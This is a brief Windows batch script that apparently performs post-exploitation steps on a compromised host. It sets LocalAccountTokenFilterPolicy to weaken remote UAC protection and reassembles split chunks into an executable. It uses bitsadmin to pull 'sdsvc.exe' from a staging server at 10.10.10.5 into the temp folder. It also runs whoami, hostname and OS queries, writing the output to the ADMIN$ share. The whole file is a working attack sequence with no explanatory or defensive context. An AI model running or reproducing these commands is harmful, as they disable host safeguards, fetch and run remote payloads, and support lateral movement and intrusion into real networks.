@echo off
cmd.exe /C reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
copy /b C:\ea00.tt+C:\ea01.tt+C:\ea02.tt+C:\ea03.tt C:\emr.exe
bitsadmin /transfer j /download /priority high http://10.10.10.5:8098/stage/sdsvc.exe C:\Windows\temp\sd2.exe
cmd.exe /Q /c whoami & hostname & (wmic os get Caption,Version /value | findstr =) 1> \\127.0.0.1\ADMIN$\__1794172592.015529 2>&1
